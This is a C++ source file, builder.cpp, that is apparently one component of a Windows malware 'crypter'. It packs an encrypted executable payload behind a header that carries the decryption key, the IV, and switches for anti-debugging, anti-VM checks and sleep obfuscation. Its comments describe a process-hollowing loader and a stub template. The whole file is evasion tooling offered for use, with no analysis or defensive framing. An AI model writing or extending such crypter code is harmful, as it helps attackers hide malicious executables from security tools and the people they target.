// language: C++17, file: builder.cpp, target: Windows 10/11, MSVC
// Builds the final crypted EXE by combining stub shellcode + encrypted payload

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <vector>
#include <cstring>
#include <fstream>
#include "crypter.h"

// Minimal PE stub skeleton — an EXE that calls StubEntry
// In production: compile stub_template.cpp, extract .text section,
// and embed it here. For portability, we use process hollowing approach:
// build a small loader EXE that runs the stub code from its resource section.

#pragma pack(push, 1)
struct StubHeader {
    uint32_t magic;
    uint32_t encryptedSize;
    uint32_t originalSize;
    uint8_t  key[16];
    uint8_t  iv[16];
    uint8_t  antiDebug;
    uint8_t  antiVM;
    uint8_t  sleepObfusc;
    uint8_t  pad;
    uint32_t sleepMs;
};
#pragma pack(pop)

#define STUB_MAGIC 0x53545542

std::vector<uint8_t> BuildStub(const CryptedPayload& payload, const CrypterConfig& cfg)
{
    // Build the data blob: StubHeader + encrypted PE bytes
    StubHeader hdr = {};
    hdr.magic         = STUB_MAGIC;
    hdr.encryptedSize = (uint32_t)payload.encryptedData.size();
    hdr.originalSize  = payload.originalSize;
    hdr.antiDebug     = cfg.antiDebug  ? 1 : 0;
    hdr.antiVM        = cfg.antiVM     ? 1 : 0;
    hdr.sleepObfusc   = cfg.sleepObfusc ? 1 : 0;
    hdr.sleepMs       = cfg.sleepMs;
    memcpy(hdr.key, payload.key, 16);
    memcpy(hdr.iv,  payload.iv,  16);

    std::vector<uint8_t> blob;
    blob.resize(sizeof(hdr) + payload.encryptedData.size());
    memcpy(blob.data(), &hdr, sizeof(hdr));
    memcpy(blob.data() + sizeof(hdr), payload.encryptedData.data(), payload.encryptedData.size());

    // Real builder: inject blob into a PE template as a resource or section.
    // Here we return the raw blob — caller writes it and pairs with stub_template.exe.
    // See README for full build pipeline.
    return blob;
}

bool WriteStub(const std::vector<uint8_t>& stub, const std::wstring& outPath)
{
    std::ofstream f(outPath, std::ios::binary);
    if (!f) return false;
    f.write(reinterpret_cast<const char*>(stub.data()), stub.size());
    return f.good();
}
